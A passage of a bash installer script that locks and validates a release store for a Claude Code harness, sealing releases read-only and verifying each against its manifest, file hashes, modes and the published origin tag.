    (cd -P "$1" 2>/dev/null && pwd)
  else
    perl -MCwd -e 'my $p = Cwd::abs_path($ARGV[0]); defined $p or exit 1; print $p' "$1" 2>/dev/null
  fi
}

# workspace_root_of <physical path> — print the git checkout <path> is inside
# (the nearest ancestor holding a .git entry) and return 0; 1 when it is in
# none. Pure path inspection: nothing in the checkout is asked or run.
workspace_root_of() {
  local d="$1"
  while [ -n "$d" ]; do
    if [ -e "$d/.git" ] || [ -L "$d/.git" ]; then
      printf '%s' "$d"
      return 0
    fi
    d="${d%/*}"
  done
  if [ -e /.git ]; then printf '/'; return 0; fi
  return 1
}

# in_workspace <physical path> — workspace_root_of, except that the release
# store is never "a workspace": it was judged as a whole by store_resolve, which
# admits a store inside a checkout only when that checkout ignores it (CR-4).
in_workspace() {
  if [ -n "$STORE_PHYS" ]; then
    case "$1/" in
      "$STORE_PHYS"/*) return 1 ;;
    esac
  fi
  workspace_root_of "$1"
}

# runs_from_release — is the copy this script runs from a release's, in a store,
# rather than a clone's? A release is exported without .git and carries its
# manifest; one that lost its manifest is still known by lying in the store at
# hand. Such a copy runs from no workspace: a checkout around the store (a home
# directory that is one) is not its clone, though git would find it from there
# (R7, SR-46).
runs_from_release() {
  local d
  [ ! -e "$REPO_DIR/.git" ] && [ ! -L "$REPO_DIR/.git" ] || return 1
  [ ! -f "$REPO_DIR/$RELEASE_MANIFEST" ] || return 0
  [ -n "$STORE_PHYS" ] && d="$(cd -P "$REPO_DIR" 2>/dev/null && pwd)" || return 1
  case "$d/" in "$STORE_PHYS"/*) return 0 ;; esac
  return 1
}

# own_store — set OWN_STORE to the release store the copy this script runs from
# lies in, and return 0; 1 when it lies in none (a clone's does not). A variable,
# not output: $(…) would drop a newline that ends the name, and so name the
# store's neighbour (SR-54). So the store's own copy
# judges its own store where CLAUDE_HARNESS_STORE is not set, as in an agent's
# session (CR-28), instead of the default one. The copy is found by its physical
# path, <store>/releases/<tag>, with its manifest or the store's current link.
# The store is named as the links in ~/.claude and the settings name it, which
# --check compares as text: the default's spelling where that is the same
# directory (a symlink there is no store), else the path this script was called by (<store>/current/scripts/…),
# else the physical one. It is not taken from those links: an agent might have
# made them. store_resolve judges this name like any other.
OWN_STORE=''
own_store() {
  local d phys s default="$HOME/.claude-harness"
  OWN_STORE=''
  [ ! -e "$REPO_DIR/.git" ] && [ ! -L "$REPO_DIR/.git" ] || return 1
  d="$(cd -P "$REPO_DIR" 2>/dev/null && pwd)" || return 1
  case "$d" in ?*/releases/*) ;; *) return 1 ;; esac
  phys="${d%/releases/*}"
  release_name_ok "${d#"$phys/releases/"}" || return 1
  [ -f "$d/$RELEASE_MANIFEST" ] || [ -L "$phys/current" ] || return 1
  case "$REPO_DIR" in
    */current|*/previous) s="${REPO_DIR%/*}" ;;
    *) s="${REPO_DIR%/releases/*}" ;;
  esac
  [ ! -L "$default" ] || default=''
  for s in "$default" "$s"; do
    [ -n "$s" ] && [ "$s" -ef "$phys" ] || continue
    OWN_STORE="$s"
    return 0
  done
  OWN_STORE="$phys"
}

# store_resolve — validate the store location and set STORE / STORE_PHYS. It
# must be absolute, outside ~/.claude (and not around it), and outside every
# workspace: never in the clone this script runs from, and inside any other git
# checkout only where that checkout IGNORES it and tracks nothing under it — a
# home directory that is itself a checkout keeps the default store usable by
# ignoring /.claude-harness/ (CR-4). A store a checkout does not ignore would be
# part of that workspace's content, so it would make that workspace the source.
# The store's own copy of this script runs from no clone (runs_from_release):
# asked by it, a store inside a clone of the harness is refused instead.
#
# Which store: the one CLAUDE_HARNESS_STORE names; without it, the one the copy
# this script runs from lies in (own_store), and for a clone's the default. A copy
# that was handed a release (put_into_effect) judges the store it was told, again,
# but for the one question it cannot answer: which clone the run was started from.
store_resolve() {
  local s claude_phys ws rel tracked why rc=0 self_ws='' self_is='the workspace install.sh runs from'
  s="${CLAUDE_HARNESS_STORE:-}"
  [ "$HANDED" -eq 0 ] || s="$HO_STORE"
  if [ -z "$s" ]; then
    if own_store; then s="$OWN_STORE"; else s="$HOME/.claude-harness"; fi
  fi
  case "$s" in
    /*) ;;
    *) bad "$STORE_ENV='$s' is not an absolute path — name the release store absolutely"; return 1 ;;
  esac
  # Repeated slashes are only spelling (macOS's $TMPDIR ends in one, so a HOME
  # built from it reads ".../T//home"): collapse them so every link names the
  # store the same way. '.' and '..' are refused, not resolved. (The slash is
  # a variable: bash 3.2 keeps a backslash-escaped one in the replacement.)
  local sl=/
  while :; do
    case "$s" in
      *//*) s="${s//$sl$sl/$sl}" ;;
      *) break ;;
    esac
  done
  case "$s/" in
    */./*|*/../*) bad "$STORE_ENV='$s' has a '.' or '..' component — name the release store plainly"; return 1 ;;
  esac
  s="${s%/}"
  [ -n "$s" ] || { bad "the release store cannot be the filesystem root"; return 1; }
  STORE_PHYS="$(phys_path "$s")" || { bad "the release store $s cannot be resolved to a physical path"; return 1; }
  # The store is named, as written and physically, in the rendered settings'
  # deny rules (store_deny_rules), where a glob or rule character would make
  # the rule match something else, or nothing (SR-21): such a path is refused,
  # not escaped (an escape the permission matcher reads differently would fail
  # open, and --check compares the rule as a string).
  case "$s$STORE_PHYS" in
    *[][*?{}\(\)\\]*|*[[:cntrl:]]*)
      bad "the release store $(skills_show "$s") (physically $(skills_show "$STORE_PHYS")) holds a character a permission rule reads as a pattern (* ? [ ] { } ( ) or a backslash) or a control character — the settings could not deny edits into it; name the release store without them ($STORE_ENV)"
      STORE_PHYS=''
      return 1
      ;;
  esac
  STORE="$s"
  claude_phys="$(phys_path "$CLAUDE_DIR")" || claude_phys="$CLAUDE_DIR"
  case "$STORE_PHYS/" in
    "$claude_phys"/*) bad "the release store $s is inside $CLAUDE_DIR — it must be outside the runtime it projects into ($STORE_ENV)"; STORE='' STORE_PHYS=''; return 1 ;;
  esac
  case "$claude_phys/" in
    "$STORE_PHYS"/*) bad "the release store $s contains $CLAUDE_DIR — it must be beside the runtime, not around it ($STORE_ENV)"; STORE='' STORE_PHYS=''; return 1 ;;
  esac
  if ws="$(workspace_root_of "$STORE_PHYS")"; then
    # DEFERRED: AB#1134 (CR-33)
    if [ "$HANDED" -eq 1 ]; then
      : # asked by the installer that started the run
    elif runs_from_release; then
      if [ -f "$ws/$INSTALL_SELF_REL" ] && [ -f "$ws/$SETTINGS_BASE_REL" ]; then
        self_ws="$ws" self_is='a clone of the harness'
      fi
    else
      self_ws="$(workspace_root_of "$(cd -P "$REPO_DIR" 2>/dev/null && pwd)")" || self_ws=''
    fi
    rel="${STORE_PHYS#"$ws"/}"
    if [ "$ws" = "$self_ws" ]; then
      bad "the release store $s is inside a git checkout ($ws), $self_is — a workspace can never hold the harness in effect; choose a store outside every checkout ($STORE_ENV)"
      STORE='' STORE_PHYS=''
      return 1
    fi
    # That checkout's config is no more to be waited for than the clone's own.
    tracked=''
    if [ "$ws" != / ]; then
      clone_limited "${REL_GIT_ENV[@]}" git "${REL_GIT_OPTS[@]}" -C "$ws" check-ignore -q --no-index -- "$rel/" >/dev/null 2>&1 || rc=$?
      if [ "$rc" -eq 0 ]; then
        tracked="$(clone_limited "${REL_GIT_ENV[@]}" git "${REL_GIT_OPTS[@]}" -C "$ws" ls-files -- "$rel" 2>/dev/null)" || rc=$?
        [ "$rc" -eq 142 ] || rc=0
      fi
    fi
    if [ "$rc" -eq 142 ] || [ "$rc" -eq 127 ]; then
      why="$(clone_stuck_why "$ws")"
      [ "$rc" -eq 142 ] || why="perl, which limits how long that may take, or git is not on PATH"
      bad "the release store $s is inside a git checkout ($ws), and whether that ignores it could not be asked: $why"
      STORE='' STORE_PHYS=''
      return 1
    fi
    if [ "$ws" = / ] || [ "$rc" -ne 0 ] || [ -n "$tracked" ]; then
      bad "the release store $s is inside a git checkout ($ws) that does not ignore it — a workspace can never hold the harness in effect; choose a store outside every checkout ($STORE_ENV), or have that checkout ignore it (e.g. '/$rel/' in $ws/.gitignore)"
      STORE='' STORE_PHYS=''
      return 1
    fi
    [ "$HANDED" -eq 1 ] || say "note: the release store $s is inside the git checkout $ws, which ignores it"
  fi
  return 0
}

# owner_of <path> — its owner's uid (BSD and GNU stat, as perms below).
owner_of() {
  local out
  out="$(stat -c '%u' "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f '%u' "$1"
}

# store_path_problem <path> — why <path> (the store, its releases/) cannot be
# trusted to hold the harness in effect, or nothing: a symlink, not a
# directory, someone else's, or writable by group or others (SR-5). A path that
# does not exist yet is fine: it is created.
store_path_problem() {
  local p="$1" m o
  [ -e "$p" ] || [ -L "$p" ] || return 0
  if [ -L "$p" ]; then echo "$p is a symlink (→ $(skills_show "$(readlink "$p")"))"; return 1; fi
  if [ ! -d "$p" ]; then echo "$p is not a directory"; return 1; fi
  o="$(owner_of "$p")" || o='?'
  if [ "$o" != "$(id -u)" ]; then echo "$p is owned by uid $o, not by you ($(id -u))"; return 1; fi
  m="$(perms "$p")" || m='?'
  case "$m" in
    *[2367][0-7]|*[0-7][2367]|'?') echo "$p is writable by group or others (mode $m)"; return 1 ;;
  esac
  return 0
}

# store_secure — judge the store and its releases/ (store_path_problem); a
# finding is a failure in every mode. Returns 1 on a finding.
store_secure() {
  local p why rc=0
  [ -n "$STORE" ] || return 0
  for p in "$STORE" "$STORE/releases"; do
    if ! why="$(store_path_problem "$p")"; then
      bad "$why — the release store must be a real directory of yours that only you can write; fix it by hand, then re-run"
      rc=1
    fi
  done
  return "$rc"
}

# store_prepare — create the store and its releases/ (mode 755, never through a
# symlink: store_secure has judged both) for a run that writes.
store_prepare() {
  [ -n "$STORE" ] || return 1
  if [ ! -d "$STORE" ]; then
    mkdir -p "${STORE%/*}" 2>/dev/null || true
    mkdir -m 755 "$STORE" || { bad "could not create the release store $STORE"; return 1; }
  fi
  if [ ! -e "$STORE/releases" ] && [ ! -L "$STORE/releases" ]; then
    mkdir -m 755 "$STORE/releases" || { bad "could not create $STORE/releases"; return 1; }
  fi
  store_secure
}

# One run changes the store at a time (R6): <store>/.lock is a directory made
# with mkdir(2) — atomic — holding the owner's pid. A second run refuses while
# the holder lives; a dead holder's lock is moved aside and taken.
LOCK_HELD=0
# pid_alive <pid> — bash's own kill, so no tool that may be missing answers for
# a live process (R27). Only "No such process" is dead: "Operation not
# permitted" is a live process this user may not signal (or a sandbox's view),
# and an answer it cannot read must not break a lock.
pid_alive() {
  local why
  why="$(LC_ALL=C; kill -0 "$1" 2>&1)" && return 0
  case "$why" in *'No such process'*) return 1 ;; esac
  return 0
}
store_lock() {
  local lock="$STORE/.lock" pid aside age
  if mkdir "$lock" 2>/dev/null; then
    printf '%s\n' "$$" >"$lock/pid"
    LOCK_HELD=1
    return 0
  fi
  if [ -L "$lock" ] || [ ! -d "$lock" ]; then
    bad "$lock is not a lock install.sh made — remove it by hand, then re-run"
    return 1
  fi
  pid="$(head -n 1 "$lock/pid" 2>/dev/null)" || pid=''
  case "$pid" in ''|*[!0-9]*) pid='' ;; esac
  if [ -n "$pid" ] && pid_alive "$pid"; then
    bad "another install.sh (pid $pid) is changing the release store $STORE — wait for it to finish; if no install.sh is running, remove $lock"
    return 1
  fi
  if [ -z "$pid" ]; then
    # Made a moment ago by a run that has not written its pid yet?
    age=$(( $(date +%s) - $(mtime "$lock") ))
    if [ "$age" -lt 60 ]; then
      bad "another install.sh is taking the lock on the release store ($lock) — wait for it to finish; if none is running, remove $lock"
      return 1
    fi
  fi
  aside="$STORE/.lock.stale.$$"
  if ! mv "$lock" "$aside" 2>/dev/null \
     || [ "$(head -n 1 "$aside/pid" 2>/dev/null)" != "$pid" ]; then
    [ ! -d "$aside" ] || mv "$aside" "$lock" 2>/dev/null || true
    bad "the lock on the release store ($lock) changed hands while it was being broken — re-run"
    return 1
  fi
  rm -rf "$aside"
  say "note: broke the lock of an install.sh that is no longer running (pid ${pid:-unrecorded})"
  if mkdir "$lock" 2>/dev/null; then
    printf '%s\n' "$$" >"$lock/pid"
    LOCK_HELD=1
    return 0
  fi
  bad "another install.sh took the lock on the release store ($lock) first — re-run"
  return 1
}
store_unlock() {
  [ "$LOCK_HELD" -eq 1 ] || return 0
  rm -rf "$STORE/.lock"
  LOCK_HELD=0
}

# release_open <tag> — make the directory of release <tag> in the store writable,
# to rename something in it or to rename it, and to put a new copy in its place:
# only between this and release_close is a release not sealed (SR-20). The marker
# is written BEFORE the first chmod, so a run killed outright at any point in
# between leaves the name of the one release the next run that holds the lock has
# to seal again (store_sweep, CR-43); a run that ends otherwise closes it itself
# (release_cleanup). The lock is held. 1, with the reason recorded, when it could
# not be opened.
release_open() {
  local dir="$STORE/releases/$1" mark="$STORE/$UNSEALED_MARK"
  UNSEALED="$1"
  if ! rm -f "$mark" || ! printf '%s\n' "$1" >"$mark"; then
    UNSEALED=''
    bad "could not write $mark, which names the release this run is about to change — nothing was changed"
    return 1
  fi
  if [ -d "$dir" ] && [ ! -L "$dir" ] && ! chmod u+w "$dir"; then
    release_close "$1" || true
    bad "could not make $dir writable to change it — it is unchanged"
    return 1
  fi
}

# release_close <tag> — seal the release's directory again and, once it is,
# remove the marker. One that is not there (moved aside) needs no seal.
release_close() {
  local dir="$STORE/releases/$1"
  if [ -d "$dir" ] && [ ! -L "$dir" ]; then chmod a-w "$dir" || return 1; fi
  rm -f "$STORE/$UNSEALED_MARK" || return 1
  UNSEALED=''
}

# release_left_open — print the release a killed run left open, by the marker; 1
# when there is no marker, 2 when it is not one release_open wrote. It is judged
# like any input: a regular file holding one line, a release name, so what it can
# name is a directory in this store's releases/ and nothing else.
release_left_open() {
  local mark="$STORE/$UNSEALED_MARK" tag='' n
  [ -e "$mark" ] || [ -L "$mark" ] || return 1
  [ -f "$mark" ] && [ ! -L "$mark" ] || return 2
  n="$(wc -c 2>/dev/null <"$mark" | tr -d ' ')" || n=''
  [ -n "$n" ] && [ "$n" -le 129 ] || return 2
  IFS= read -r tag 2>/dev/null <"$mark" || return 2
  release_name_ok "$tag" && [ "$n" -eq "$((${#tag} + 1))" ] || return 2
  printf '%s' "$tag"
}

# DEFERRED: AB#1134
# work_dir_live <dir> — may a run still be using this work directory? Its owner's
# pid is alive, or it names no owner and is less than a minute old: made a
# moment ago by a run that has not written its pid yet (as for the lock).
work_dir_live() {
  local pid
  [ -d "$1" ] && [ ! -L "$1" ] || return 1
  pid="$(head -n 1 "$1/owner" 2>/dev/null)" || pid=''
  case "$pid" in
    ''|*[!0-9]*) [ $(( $(date +%s) - $(mtime "$1") )) -lt 60 ] ;;
    *) pid_alive "$pid" ;;
  esac
}

# store_sweep — with the lock held, finish what a killed run left in the store
# (SR-22, CR-14, CR-43): the release it had open for writing is sealed again,
# whatever it holds, since what is judged after is its content, not the marker
# (release_left_open); a release copy moved aside to be replaced (.retired.<tag>.<pid>)
# goes back when releases/<tag> is missing — a `previous` naming it would
# otherwise dangle — and is removed when it was replaced; a staging directory,
# a half-made pointer and a broken lock's remains are removed, and so is a work
# directory no run owns (work_dir_live): --check and the dry runs hold one
# without the lock, and a check whose directory is taken away fails for nothing
# (SR-30). What it puts back is still verified before it is ever put into effect.
store_sweep() {
  local p name tag rc=0
  [ "$LOCK_HELD" -eq 1 ] || return 0
  tag="$(release_left_open)" || rc=$?
  case "$rc" in
    0)
      if release_close "$tag"; then
        say "note: an interrupted run had releases/$tag open for writing — it is sealed read-only again"
      else
        bad "could not seal $STORE/releases/$tag again, which an interrupted run had open for writing — make it read-only by hand (chmod a-w), then re-run"
      fi
      ;;
    2)
      warn "$STORE/$UNSEALED_MARK is not a marker install.sh wrote — removed; it sealed nothing"
      remove_tree "$STORE/$UNSEALED_MARK"
      ;;
  esac
  for p in "$STORE"/.retired.*; do
    [ -e "$p" ] || [ -L "$p" ] || continue
    name="${p##*/}" tag="${name#.retired.}" tag="${tag%.*}"
    if release_name_ok "$tag" && [ ! -e "$STORE/releases/$tag" ] && [ ! -L "$STORE/releases/$tag" ] \
       && [ -d "$p" ] && [ ! -L "$p" ]; then
      release_open "$tag" || continue
      chmod u+w "$p" 2>/dev/null || true
      if mv "$p" "$STORE/releases/$tag" 2>/dev/null; then
        release_close "$tag" || bad "could not seal $STORE/releases/$tag read-only"
        say "note: put back releases/$tag, which an interrupted run had moved aside to replace"
        continue
      fi
      release_close "$tag" || true
      bad "could not put $p back as $STORE/releases/$tag — move it back by hand, then re-run"
      continue
    fi
    remove_tree "$p"
  done
  for p in "$STORE"/.install-work.*; do
    [ -e "$p" ] || [ -L "$p" ] || continue
    work_dir_live "$p" || remove_tree "$p"
  done
  for p in "$STORE"/.staging.* "$STORE"/.lock.stale.* \
           "$STORE/.current.new" "$STORE/.previous.new" "$STORE/$SWITCH_JOURNAL.new" \
           "$STORE/.$ORIGIN_PIN.new"; do
    [ -e "$p" ] || [ -L "$p" ] || continue
    remove_tree "$p"
  done
  return 0
}

# A release name: a tag that is also a plain directory name.
release_name_ok() {
  case "$1" in
    ''|[!A-Za-z0-9]*|*[!A-Za-z0-9._+-]*|*.lock|*..*) return 1 ;;
  esac
  [ "${#1}" -le 128 ]
}

# release_case_collision <tag> — print the release in the store whose name
# differs from <tag> only in letter case, and return 0; 1 when there is none.
# On a case-insensitive filesystem they are ONE directory, so rolling one out
# would retire the other (R16).
release_case_collision() {
  local tag="$1" d name lc
  lc="$(printf '%s' "$tag" | LC_ALL=C tr '[:upper:]' '[:lower:]')"
  for d in "$STORE/releases"/*; do
    [ -e "$d" ] || [ -L "$d" ] || continue
    name="${d##*/}"
    [ "$name" != "$tag" ] || continue
    if [ "$(printf '%s' "$name" | LC_ALL=C tr '[:upper:]' '[:lower:]')" = "$lc" ]; then
      printf '%s' "$name"
      return 0
    fi
  done
  return 1
}

# release_pointer <current|previous> — read <store>/<name>. Sets REL_TAG and
# REL_DIR (physical). Returns 1 when there is no such pointer, 2 when it is
# malformed (REL_WHY says how): not a link, not to releases/<tag>, or resolving
# anywhere but the store's own releases/<tag>.
release_pointer() {
  local p="$STORE/$1" t
  REL_TAG='' REL_DIR='' REL_WHY=''
  if [ ! -L "$p" ]; then
    if [ -e "$p" ]; then REL_WHY="$p is not a link to a release"; return 2; fi
    return 1
  fi
  # The link text is printed quoted (SR-22): a planted link cannot forge a line.
  t="$(readlink "$p")"
  case "$t" in
    releases/*) REL_TAG="${t#releases/}" ;;
    *) REL_WHY="$p points to $(skills_show "$t"), not to releases/<tag> in the store"; return 2 ;;
  esac
  if ! release_name_ok "$REL_TAG"; then
    REL_WHY="$p points to $(skills_show "$t"), which is not a release name"; REL_TAG=''; return 2
  fi
  if [ -L "$STORE/releases/$REL_TAG" ] || [ ! -d "$STORE/releases/$REL_TAG" ]; then
    REL_WHY="$p points to releases/$REL_TAG, which is not a directory in the store"; REL_TAG=''; return 2
  fi
  REL_DIR="$(cd -P "$STORE/releases/$REL_TAG" 2>/dev/null && pwd)" || REL_DIR=''
  if [ "$REL_DIR" != "$STORE_PHYS/releases/$REL_TAG" ]; then
    REL_WHY="$p resolves to ${REL_DIR:-nothing}, not into the store's releases/"; REL_TAG='' REL_DIR=''; return 2
  fi
  return 0
}

# release_manifest_problem <dir> <tag> — print why <dir> is not release <tag> by
# its manifest's shape, and return 1; nothing and 0 when the manifest describes
# it. Content is judged by release_verify_copy.
release_manifest_problem() {
  local m="$1/$RELEASE_MANIFEST"
  if [ -L "$m" ] || [ ! -f "$m" ]; then
    echo "has no manifest ($RELEASE_MANIFEST)"
    return 1
  fi
  if ! jq -e --arg tag "$2" --arg schema "$RELEASE_SCHEMA" \
      '.schema == $schema and .tag == $tag and (.commit | type == "string")
       and (.tree | type == "string")
       and (.files | type == "array") and (.files | length > 0)
       and (.files | all(type == "object" and (.path | type == "string")
                         and (.sha256 | type == "string") and (.blob | type == "string")))
       and ((.links // []) | type == "array")
       and ((.links // []) | all(type == "object" and (.path | type == "string") and (.target | type == "string")))' \
      "$m" >/dev/null 2>&1; then
    echo "has a manifest that does not describe release $2"
    return 1
  fi
  return 0
}

# link_target_problem <link path in the release> <target> — why a symlink in a
# release could point outside it (SR-11), or nothing. Admitted: a relative
# target whose leading '..' components climb no higher than the release root,
# followed by no '..' at all. That shape stays inside the release however other
# links inside it resolve (each obeys the same rule), where a '..' after a
# component could climb out through a link to a shallower directory.
link_target_problem() {
  local path="$1" target="$2" depth=0 c seen_name=0
  local -a parts=()
  case "$target" in
    '') echo "has an empty target"; return 1 ;;
    /*) echo "has an absolute target ($(show_text "$target"))"; return 1 ;;
  esac
  IFS=/ read -r -a parts < <(printf '%s\n' "$path")
  for c in ${parts[@]+"${parts[@]}"}; do
    [ -z "$c" ] || depth=$((depth + 1))
  done
  depth=$((depth - 1))
  parts=()
  IFS=/ read -r -a parts < <(printf '%s\n' "$target")
  for c in ${parts[@]+"${parts[@]}"}; do
    case "$c" in
      ''|.) ;;
      ..)
        if [ "$seen_name" -eq 1 ]; then echo "has a '..' after a name in its target ($(show_text "$target"))"; return 1; fi
        depth=$((depth - 1))
        if [ "$depth" -lt 0 ]; then echo "points above the release ($(show_text "$target"))"; return 1; fi
        ;;
      *) seen_name=1 ;;
    esac
  done
  return 0
}

# The hasher for sha256, as an array in RELEASE_HASHER (sha256sum, else shasum).
RELEASE_HASHER=()
release_hasher() {
  [ "${#RELEASE_HASHER[@]}" -eq 0 ] || return 0
  if command -v sha256sum >/dev/null 2>&1; then
    RELEASE_HASHER=(sha256sum)
  elif command -v shasum >/dev/null 2>&1; then
    RELEASE_HASHER=(shasum -a 256)
  else
    return 1
  fi
}

# release_published <dir> <tag> — is the copy of release <tag> in the store
# still a PUBLISHED release (SR-15)? Its manifest names the commit it was
# exported from and the origin it was verified against at rollout. That origin
# must be the pinned one (SR-3), which is asked now, and its tag <tag> must name
# that commit. The commit is fetched into the run's fresh repository, where
# release_verify_copy anchors the manifest to it. No clone is asked, so the
# verdict is the same from every clone (REQ-1029). A release recorded before the
# pin was changed is refused whatever either origin publishes (CR-25); rolling it
# out again records it under the pin. Sets REL_PUB_WHY and returns
# 1 on a finding; 0 with REL_PUB_ORIGIN set.
REL_PUB_WHY='' REL_PUB_ORIGIN=''
release_published() {
  local dir="$1" tag="$2" commit url rc=0
  REL_PUB_WHY='' REL_PUB_ORIGIN=''
  commit="$(jq -r '.commit // empty' "$dir/$RELEASE_MANIFEST" 2>/dev/null)" || commit=''
  url="$(jq -r '.origin // empty' "$dir/$RELEASE_MANIFEST" 2>/dev/null)" || url=''
  if [ -z "$url" ]; then
    REL_PUB_WHY="has a manifest that records no origin, so whether it is published cannot be asked"
    return 1
  fi
  if [ "$url" != "$ORIGIN_URL" ]; then
    REL_PUB_WHY="was recorded under another origin ($(origin_show "$url")) than the one pinned in the store ($(origin_show "$ORIGIN_URL"))$(origin_user_note "$url" "$ORIGIN_URL"): if the pinned one publishes it, roll it out again: $SELF_CMD --release $tag"
    return 1
  fi
  origin_ask "$url" "$tag" tip || rc=$?
  case "$rc" in
    0) ;;
    3) REL_PUB_WHY="is not a published release: its origin ($(origin_show "$url")) has no tag $tag"; return 1 ;;
    *) REL_PUB_WHY="could not be verified as published: its origin ($(origin_show "$url")) could not be asked — $ORIGIN_WHY"; return 1 ;;
  esac
  if [ "$ORIGIN_TAG_COMMIT" != "$commit" ]; then
    REL_PUB_WHY="is not the published release: its origin's ($(origin_show "$url")) tag $tag names $ORIGIN_TAG_COMMIT, but the store's copy was exported from ${commit:-an unknown commit}"
    return 1
  fi
  REL_PUB_ORIGIN="$url"
  return 0
}

# release_exec_problem <dir> <paths file> — print the first file under <dir>
# whose execute bit is not what the release's tree records, and return 1 (SR-32);
# nothing and 0 when none differs. <paths file> lists the tree's executable files
# (git mode 100755), one per line, sorted (LC_ALL=C). As release_export writes
# them, an executable has all three execute bits (0555) and any other file, the
# manifest included, has none (0444): a hook without its bit exits 126, which
# Claude Code does not read as a refusal. Then the first entry with any other
# permission changed (AB#1039): a file that is not exactly 0444 or 0555, above all
# one you can write, or a directory not everyone can read and search.
release_exec_problem() {
  local p
  p="$( (cd "$1" && find . -type f -perm -111 -print) | sed 's|^\./||' | LC_ALL=C sort \
        | LC_ALL=C comm -23 "$2" -)" || { printf 'its execute bits could not be read'; return 1; }
  if [ -n "$p" ]; then
    printf '%s is not executable, but the release has it executable' "$(show_text "${p%%$'\n'*}")"
    return 1
  fi
  p="$( (cd "$1" && find . -type f \( -perm -100 -o -perm -010 -o -perm -001 \) -print) | sed 's|^\./||' | LC_ALL=C sort \
        | LC_ALL=C comm -13 "$2" -)" || { printf 'its execute bits could not be read'; return 1; }
  if [ -n "$p" ]; then
    printf '%s is executable, but the release does not have it executable' "$(show_text "${p%%$'\n'*}")"
    return 1
  fi
  p="$(cd "$1" && find . \( -type f ! -perm 444 ! -perm 555 \) -o \( -type d ! -perm -555 \) | LC_ALL=C sort)" \
    || { printf 'its permissions could not be read'; return 1; }
  if [ -n "$p" ]; then
    p="${p%%$'\n'*}" p="${p#./}"
    printf '%s has mode %s, not the one a release is sealed with' "$(show_text "$p")" "$(perms "$1/$p")"
    return 1
  fi
  return 0
}

# release_verify_copy <dir> <tag> — is the copy of release <tag> in the store
# exactly what its manifest says (SR-5, R5)? Every file is re-hashed (sha256
# and git blob id) and every link re-read; anything the manifest does not list
# — a file, a link, a directory, a fifo — is refused, as is a link target that
# could leave the release (SR-11), anything not owned by you or writable by
# group/others, and a directory or a file you can write (a release is sealed
# read-only, SR-20, AB#1039). The manifest itself is then anchored to the commit it names, read
# from the fresh repository that commit was fetched into from origin
# (release_published, or release_verify_tag for a re-rolled tag — never the
# clone's objects, SR-16): that commit's tree must be the manifest's, file by
# file, and every file's mode the one it was sealed with (release_exec_problem). Prints
# the problem and returns 1, or prints a one-line summary and returns 0.
release_verify_copy() (
  # t is not local (the function is a subshell): bash 3.2 runs the EXIT trap when
  # the locals are gone, and its complaint would name this script's path raw.
  local dir="$1" tag="$2" why commit tree n_files n_links p want got lt differs
  why="$(release_manifest_problem "$dir" "$tag")" || { echo "$why"; exit 1; }
  release_hasher || { echo "cannot be re-hashed: neither sha256sum nor shasum is on PATH"; exit 1; }
  # Its temp files live in the run's work directory in the store (SR-23): with
  # none, there is nothing to verify against, and nowhere else is used.
  [ -n "$RUN_WORK" ] && [ -d "$RUN_WORK" ] || { echo "cannot be verified: the run has no work directory in the release store${RUN_WORK_WHY:+ ($RUN_WORK_WHY)}"; exit 1; }
  t="$(mktemp -d "$RUN_WORK/install-verify.XXXXXX")" || { echo "cannot be verified: no temp directory in the run's work directory"; exit 1; }
  trap 'rm -rf "$t"' EXIT
  p="$(cd "$dir" && find . \( ! -user "$(id -u)" -o \( \( -perm -020 -o -perm -002 \) ! -type l \) \) -print 2>/dev/null | head -n 1)"
  if [ -n "$p" ]; then
    echo "holds $(show_text "${p#./}"), which is not yours, or which group or others can write"
    exit 1
  fi
  if ! jq -r '.files[] | [.path, .sha256, .blob] | @tsv' "$dir/$RELEASE_MANIFEST" >"$t/files.tsv" \
     || ! jq -r '(.links // [])[] | [.path, .target] | @tsv' "$dir/$RELEASE_MANIFEST" >"$t/links.tsv"; then
    echo "has a manifest that cannot be read"
    exit 1
  fi
  cut -f1 "$t/files.tsv" >"$t/fpaths"
  cut -f1 "$t/links.tsv" >"$t/lpaths"
  n_files="$(wc -l <"$t/fpaths" | tr -d ' ')" n_links="$(wc -l <"$t/lpaths" | tr -d ' ')"
  # What is there, by type, against what the manifest lists.
  { cat "$t/fpaths"; printf '%s\n' "$RELEASE_MANIFEST"; } | LC_ALL=C sort >"$t/want.f"
  LC_ALL=C sort "$t/lpaths" >"$t/want.l"
  (cd "$dir" && find . -mindepth 1 -type f -print) | sed 's|^\./||' | LC_ALL=C sort >"$t/got.f"
  (cd "$dir" && find . -mindepth 1 -type l -print) | sed 's|^\./||' | LC_ALL=C sort >"$t/got.l"
  (cd "$dir" && find . -mindepth 1 ! -type f ! -type l ! -type d -print) | sed 's|^\./||' >"$t/got.o"
  if ! cmp -s "$t/want.f" "$t/got.f" || ! cmp -s "$t/want.l" "$t/got.l" || [ -s "$t/got.o" ]; then
    # DEFERRED: AB#1134 (CR-16)
    p="$(LC_ALL=C comm -3 "$t/want.f" "$t/got.f" | head -n 1)"
    [ -n "$p" ] || p="$(LC_ALL=C comm -3 "$t/want.l" "$t/got.l" | head -n 1)"
    [ -n "$p" ] || p="$(head -n 1 "$t/got.o")"
    case "$p" in
      $'\t'*) echo "holds $(show_text "${p#$'\t'}"), which its manifest does not list (or not as that type)" ;;
      *) echo "is missing $(show_text "$p"), which its manifest lists (or holds it as another type)" ;;
    esac
    exit 1
  fi
  # Directories: only the parents of what the manifest lists.
  { cat "$t/fpaths" "$t/lpaths"; } | while IFS= read -r p; do
    while :; do
      case "$p" in */*) p="${p%/*}"; printf '%s\n' "$p" ;; *) break ;; esac
    done
  done | LC_ALL=C sort -u >"$t/want.d"
  (cd "$dir" && find . -mindepth 1 -type d -print) | sed 's|^\./||' | LC_ALL=C sort >"$t/got.d"
  if ! cmp -s "$t/want.d" "$t/got.d"; then
    echo "holds the directory $(show_text "$(LC_ALL=C comm -13 "$t/want.d" "$t/got.d" | head -n 1)"), which its manifest does not account for"
    exit 1
  fi
  # Sealed: no directory of a release may be written, by you either (SR-20).
  p="$(cd "$dir" && find . -type d -perm -200 -print 2>/dev/null | head -n 1)"
  if [ -n "$p" ]; then
    p="${p#./}"
    echo "holds the directory $(show_text "${p:-.}") writable — a release is sealed read-only once exported"
    exit 1
  fi
  # Content: sha256 and git blob id of every file.
  # DEFERRED: AB#1134 (R23)
  (cd "$dir" && tr '\n' '\0' <"$t/fpaths" | xargs -0 "${RELEASE_HASHER[@]}") 2>/dev/null \
    | cut -c1-64 >"$t/sha" || {
      p="$(cd "$dir" && find . -type f ! -perm -400 -print 2>/dev/null | head -n 1)"
